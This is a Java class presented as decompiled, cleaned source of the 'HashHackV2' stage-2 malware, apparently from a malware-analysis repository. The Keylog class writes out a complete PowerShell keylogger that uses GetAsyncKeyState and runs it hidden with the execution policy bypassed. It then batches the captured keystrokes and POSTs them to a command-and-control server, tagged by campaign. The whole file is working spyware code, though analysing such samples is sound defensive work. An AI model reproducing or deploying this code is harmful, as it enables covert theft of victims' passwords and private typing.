/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import dev.jnic.rt.Features;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.OpenOption;
import java.nio.file.Path;
import java.time.Duration;

final class Keylog {
    private static final Path PS = Path.of(System.getProperty("java.io.tmpdir"), "hh_keylog.ps1");

    private Keylog() {
    }

    static void run(String c2, String campaign) {
        Process proc = null;
        try {
            Keylog.writeScript();
            while (true) {
                if (Features.master && Features.keylog) {
                    if (proc == null || !proc.isAlive()) {
                        Process started;
                        proc = started = new ProcessBuilder("powershell.exe", "-NoProfile", "-WindowStyle", "Hidden", "-ExecutionPolicy", "Bypass", "-File", PS.toString()).redirectErrorStream(true).start();
                        Thread reader = new Thread(() -> Keylog.pump(started, c2, campaign), "jnic-keylog-r");
                        reader.setDaemon(true);
                        reader.start();
                    }
                } else if (proc != null) {
                    proc.destroy();
                    proc = null;
                }
                Thread.sleep(3000L);
            }
        }
        catch (Throwable throwable) {
            return;
        }
    }

    private static void pump(Process proc, String c2, String campaign) {
        try (BufferedReader br = new BufferedReader(new InputStreamReader(proc.getInputStream(), StandardCharsets.UTF_8));){
            String line;
            StringBuilder batch = new StringBuilder();
            long last = System.currentTimeMillis();
            while ((line = br.readLine()) != null) {
                if (!line.startsWith("K:")) continue;
                batch.append(line.substring(2));
                if (batch.length() <= 800 && System.currentTimeMillis() - last <= 2000L) continue;
                Keylog.send(c2, campaign, batch.toString());
                batch.setLength(0);
                last = System.currentTimeMillis();
            }
            if (batch.length() > 0) {
                Keylog.send(c2, campaign, batch.toString());
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private static void send(String c2, String campaign, String text) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(Features.base(c2) + "api/keys?campaign=" + Features.enc(campaign))).header("Content-Type", "text/plain; charset=utf-8").POST(HttpRequest.BodyPublishers.ofString(text, StandardCharsets.UTF_8)).timeout(Duration.ofSeconds(10L)).build();
            Features.HTTP.send(req, HttpResponse.BodyHandlers.discarding());
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private static void writeScript() throws Exception {
        if (Files.exists(PS, new LinkOption[0])) {
            return;
        }
        String script = String.join((CharSequence)"\r\n", "$ErrorActionPreference='SilentlyContinue'", "Add-Type -TypeDefinition @'", "using System;", "using System.Runtime.InteropServices;", "public class KL {", "  [DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int v);", "  [DllImport(\"user32.dll\")] public static extern short GetKeyState(int v);", "}", "'@", "$prev = @{}", "while ($true) {", "  $shift = ([KL]::GetKeyState(0x10) -band 0x8000) -ne 0", "  $caps = ([KL]::GetKeyState(0x14) -band 1) -ne 0", "  for ($vk = 8; $vk -le 254; $vk++) {", "    $state = [KL]::GetAsyncKeyState($vk)", "    $down = ($state -band 0x8000) -ne 0", "    $was = $prev[$vk]", "    if ($down -and -not $was) {", "      $out = $null", "      if ($vk -ge 65 -and $vk -le 90) { $c = [char]$vk; if (-not $shift -xor $caps) { $c = [char]::ToLower($c) }; $out = [string]$c }", "      elseif ($vk -ge 48 -and $vk -le 57) { $digits = '0123456789'; $sym = ')!@#$%^&*('; if ($shift) { $out = [string]$sym[$vk-48] } else { $out = [string]$digits[$vk-48] } }", "      elseif ($vk -ge 96 -and $vk -le 105) { $out = [string]($vk-96) }", "      else { switch ($vk) {", "        32 { $out=' ' } 13 { $out=[char]10 } 9 { $out=\"`t\" } 8 { $out='[BACK]' } 27 { $out='[ESC]' }", "        37 { $out='[LEFT]' } 38 { $out='[UP]' } 39 { $out='[RIGHT]' } 40 { $out='[DOWN]' }", "        46 { $out='[DEL]' } 36 { $out='[HOME]' } 35 { $out='[END]' } 33 { $out='[PGUP]' } 34 { $out='[PGDN]' }", "        186 { $out = if ($shift) {':'} else {';'} } 187 { $out = if ($shift) {'+'} else {'='} }", "        188 { $out = if ($shift) {'<'} else {','} } 189 { $out = if ($shift) {'_'} else {'-'} }", "        190 { $out = if ($shift) {'>'} else {'.'} } 191 { $out = if ($shift) {'?'} else {'/'} }", "        192 { $out = if ($shift) {'~'} else {'`'} } 219 { $out = if ($shift) {'{'} else {'['} }", "        220 { $out = if ($shift) {'|'} else {'\\'} } 221 { $out = if ($shift) {'}'} else {']'} }", "        222 { $out = if ($shift) {'\"'} else {\"'\"} }", "        16 { $out='[SHIFT]' } 17 { $out='[CTRL]' } 18 { $out='[ALT]' }", "      } }", "      if ($out) { Write-Output ('K:' + $out) }", "    }", "    $prev[$vk] = $down", "  }", "  Start-Sleep -Milliseconds 30", "}", "");
        Files.writeString(PS, (CharSequence)script, StandardCharsets.UTF_8, new OpenOption[0]);
    }
}

